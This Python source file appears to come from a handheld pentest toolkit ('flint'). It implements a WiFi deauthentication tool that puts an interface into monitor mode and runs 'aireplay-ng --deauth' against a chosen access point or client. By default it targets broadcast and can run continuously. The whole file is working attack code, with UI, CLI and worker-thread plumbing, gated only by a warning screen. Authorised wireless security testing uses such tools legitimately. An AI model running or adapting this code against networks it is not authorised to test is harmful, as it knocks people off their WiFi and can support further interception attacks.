from __future__ import annotations
from flint.core.i18n import N_, tr
import threading
import time
from typing import Any, Callable

from flint.core.dependency import Dependency
from flint.core.nav_mixin import NavigationMixin
from flint.core.tool import flint_tool
from flint.display.config import ScaledDraw, _default_font
from flint.display.theme import ERROR, SUCCESS, INFO
from flint.ui.monitor_unavailable import MonitorGate
from flint.ui.theme import Theme
from pixie.screens.param_screen import ParamScreen, ParamDef
from flint.ui.key_hints import render_key_hints
from pixie.screens.warning_screen import WarningScreen
from pixie.layout import text_row_height
from tools.wifi._iface import enter_monitor_mode, exit_monitor_mode, resolve_monitor_iface

# Custom flat header (title text at y=3, no gradient chrome); height derived
# from font metrics instead of a hand-picked literal (ADR-0020). Theme(), not
# pixie.tokens.TEXT_SIZE, is the source here — raw_color_guard bans tools/
# from importing raw tokens directly (Theme.font_size_xs == TEXT_SIZE["xs"]).
_HEADER_H = 3 + text_row_height(Theme().font_size_xs)


@flint_tool
class WifiDeauth(NavigationMixin):
    id = "wifi_deauth"
    name = N_('DEAUTH')
    category = N_('WiFi')
    icon = chr(0xF0E7)  # fa-bolt
    help_text = N_('Sends 802.11 deauthentication frames to disconnect clients.\n\n# Controls\n▲▼      Select target\nOK      Start / stop attack\nESC     Exit\n')
    dependencies = [Dependency(name="aireplay-ng", required=True)]

    cli_params: list[ParamDef] = [
        ParamDef(key="bssid", label=tr('AP MAC'), type="string", default=""),
        ParamDef(key="client", label=tr('Client'), type="string", default=""),
        ParamDef(key="count", label=tr('Count'), type="int", default=0, min=0, max=9999),
        ParamDef(key="iface", label=tr('Iface'), type="string", default="wlan0mon"),
    ]

    def __init__(self) -> None:
        self._gate = MonitorGate()
        self._running = False
        self._packets = 0
        self._error: str | None = None
        self._param_screen: ParamScreen | None = None
        self._ctx: Any = None
        self._warning = WarningScreen()
        self._mon_iface: str | None = None

    def init(self, ctx: Any) -> None:
        self._gate.check(ctx)
        self._ctx = ctx
        self._warning = WarningScreen()
        self._nav_init("CONFIG")
        self._running = False
        self._packets = 0
        self._error = None
        self._param_screen = None
        self._mon_iface = None

    def deinit(self, ctx: Any) -> None:
        self._running = False
        self._stop_monitor_mode(ctx)
        self._ctx = None

    def cli_run(
        self,
        ctx: Any,
        args: dict,
        emit: Callable[[dict], None],
        should_stop: Callable[[], bool],
    ) -> None:
        if self._running:
            emit({"type": "line", "text": "deauth attack is already running"})
            return
        if ctx.hal.wifi_monitor_iface() is None:
            emit({"type": "line", "text": "monitor mode not available"})
            return

        self._ctx = ctx
        self._enter_config(ctx)
        assert self._param_screen is not None
        for key in ("bssid", "client", "count", "iface"):
            if key in args:
                self._param_screen.set_value(key, args[key])

        self._running = True
        self._packets = 0
        self._error = None
        threading.Thread(target=self._attack_worker, daemon=True).start()

        v = self._param_screen.values
        bssid = str(v.get("bssid", "")).strip() or "FF:FF:FF:FF:FF:FF"
        emit({"type": "line", "text": f"deauth starting: bssid={bssid} iface={v.get('iface')}"})

        reported = 0
        while self._running and not should_stop():
            if self._packets != reported:
                emit({"type": "line", "text": f"packets: {self._packets}"})
                reported = self._packets
            time.sleep(0.5)

        self._running = False
        error = self._error
        if error:
            emit({"type": "line", "text": f"error: {error}"})
        emit({"type": "result", "data": {"packets": self._packets}})

    def render(self, c: ScaledDraw, img, theme=None) -> None:
        if self._gate.blocked:
            self._gate.render(c, img, theme or Theme())
            return
        _t = theme or Theme()
        c.rectangle([0, 0, img.width, img.height], fill=_t.bg)
        if not self._warning.acknowledged:
            self._warning.render(c, img, _t)
            return
        if self.current_view == "CONFIG":
            self._render_config(c, img, _t)
        else:
            self._render_status(c, img, _t)

    def on_key(self, ctx: Any, key: str) -> str | None:
        if self._gate.blocked:
            return self._gate.on_key(ctx, key)
        if not self._warning.acknowledged:
            result = self._warning.on_key(key)
            if result == "BACK":
                return "BACK"
            if self._warning.acknowledged:
                self._enter_config(ctx)
            return None
        if self.current_view == "CONFIG":
            return self._on_key_config(ctx, key)
        else:
            return self._on_key_status(ctx, key)

    # ------------------------------------------------------------------
    # Internal: state transitions
    # ------------------------------------------------------------------

    def _enter_config(self, ctx: Any) -> None:
        ifaces = ctx.hal.sys_net_interfaces() or ["wlan0mon"]
        fallback_iface = ifaces[0] if ifaces else "wlan0mon"
        default_iface = resolve_monitor_iface(ctx, fallback_iface)

        self._param_screen = ParamScreen(
            title=tr('Deauth'),
            params=[
                ParamDef(
                    key="bssid", label=tr('AP MAC'), type="string", default="",
                    description=tr('Target AP BSSID (empty = broadcast)'),
                ),
                ParamDef(
                    key="client", label=tr('Client'), type="string", default="",
                    description=tr('Client MAC for targeted deauth (empty = all)'),
                ),
                ParamDef(
                    key="count", label=tr('Count'), type="int", default=0,
                    min=0, max=9999,
                    description=tr('Packets to send (0 = continuous)'),
                ),
                ParamDef(
                    key="iface", label=tr('Iface'), type="iface",
                    default=default_iface, choices=ifaces,
                    description=tr('Monitor-mode interface'),
                ),
            ],
        )

    def _on_key_config(self, ctx: Any, key: str) -> str | None:
        if self._param_screen is None:
            return None
        result = self._param_screen.on_key(key)
        if result == "RUN":
            self._nav_push("STATUS")
            self._running = True
            self._packets = 0
            self._error = None
            threading.Thread(target=self._attack_worker, daemon=True).start()
        elif result == "BACK" or key == "BACK":
            return "BACK"
        return None

    def _on_key_status(self, ctx: Any, key: str) -> str | None:
        if key == "OK":
            if self._running:
                self._running = False
            else:
                return self._nav_pop()
        elif key == "BACK":
            self._running = False
            return self._nav_pop()
        return None

    # ------------------------------------------------------------------
    # argv construction (testable without running a thread)
    # ------------------------------------------------------------------

    def _build_argv(self) -> list[str]:
        if self._param_screen is None:
            return []
        v = self._param_screen.values
        bssid = str(v.get("bssid", "")).strip() or "FF:FF:FF:FF:FF:FF"
        client = str(v.get("client", "")).strip()
        count = str(v.get("count", 0))
        iface = self._mon_iface or str(v.get("iface", "wlan0mon"))

        argv = ["aireplay-ng", "--deauth", count, "-a", bssid]
        if client:
            argv += ["-c", client]
        argv.append(iface)
        return argv

    def _stop_monitor_mode(self, ctx: Any) -> None:
        """Hand the dongle back to managed mode. aireplay-ng needs an
        interface already in monitor mode — handing it a managed-mode
        interface makes it fall back to its own raw ioctl(SIOCSIWMODE),
        which races NetworkManager for ownership and either hangs or fails
        with "Device or resource busy" (confirmed on hardware). Mirrors
        device_finder.py / station_scan.py's enter_monitor_mode() use."""
        if self._mon_iface is not None and ctx is not None:
            try:
                exit_monitor_mode(ctx, self._mon_iface)
            except Exception:
                pass
            self._mon_iface = None

    # ------------------------------------------------------------------
    # Worker thread
    # ------------------------------------------------------------------

    def _attack_worker(self) -> None:
        if self._param_screen is None:
            self._running = False
            return
        iface = str(self._param_screen.values.get("iface", "wlan0mon"))
        try:
            self._mon_iface = enter_monitor_mode(self._ctx, iface)
        except Exception as e:
            self._error = str(e)
            self._running = False
            return

        argv = self._build_argv()
        if not argv:
            self._running = False
            self._stop_monitor_mode(self._ctx)
            return
        try:
            def _on_line(line: str) -> None:
                self._packets += line.count("DeAuth")

            self._ctx.hal.sys_spawn(argv, _on_line, lambda: not self._running)
        except Exception as e:
            self._error = str(e)
        finally:
            self._running = False
            self._stop_monitor_mode(self._ctx)

    # ------------------------------------------------------------------
    # Rendering
    # ------------------------------------------------------------------

    def _render_header(self, c: ScaledDraw, img, title: str, _t: Theme) -> None:
        font = _default_font(_t.font_size_xs)
        c.rectangle([0, 0, img.width, _HEADER_H], fill=_t.status_bg)
        c.text((4, 3), title, fill=_t.accent, font=font)

    def _render_config(self, c: ScaledDraw, img, _t: Theme) -> None:
        self._render_header(c, img, tr('DEAUTH'), _t)
        if self._param_screen is not None:
            self._param_screen.render(c, img, _t)

    def _render_status(self, c: ScaledDraw, img, _t: Theme) -> None:
        font_sm = _default_font(_t.font_size_xs)
        self._render_header(c, img, tr('DEAUTH'), _t)

        y = _HEADER_H + 6
        status_color = INFO if self._running else _t.muted
        status_text = tr('RUNNING') if self._running else tr('STOPPED')
        c.text((4, y), tr('Status: {status_text}').format(status_text=status_text), fill=status_color, font=font_sm)
        y += 14

        if self._param_screen:
            v = self._param_screen.values
            bssid = str(v.get("bssid", "")).strip() or "FF:FF:FF:FF:FF:FF"
            client = str(v.get("client", "")).strip()
            iface = str(v.get("iface", ""))
            c.text((4, y), tr('AP:     {bssid}').format(bssid=bssid), fill=_t.fg, font=font_sm)
            y += 13
            if client:
                c.text((4, y), tr('Client: {client}').format(client=client), fill=_t.fg, font=font_sm)
                y += 13
            c.text((4, y), tr('Iface:  {iface}').format(iface=iface), fill=_t.muted, font=font_sm)
            y += 13

        c.text((4, y), tr('Packets: {value_0}').format(value_0=self._packets), fill=SUCCESS, font=font_sm)
        y += 13

        if self._error:
            c.text((4, y), tr('ERR: {value_0}').format(value_0=self._error[:44]), fill=ERROR, font=font_sm)

        hint = [("OK", tr('Stop'))] if self._running else [("OK", tr('Back'))]
        render_key_hints(c, img, hint, text_color=_t.muted)
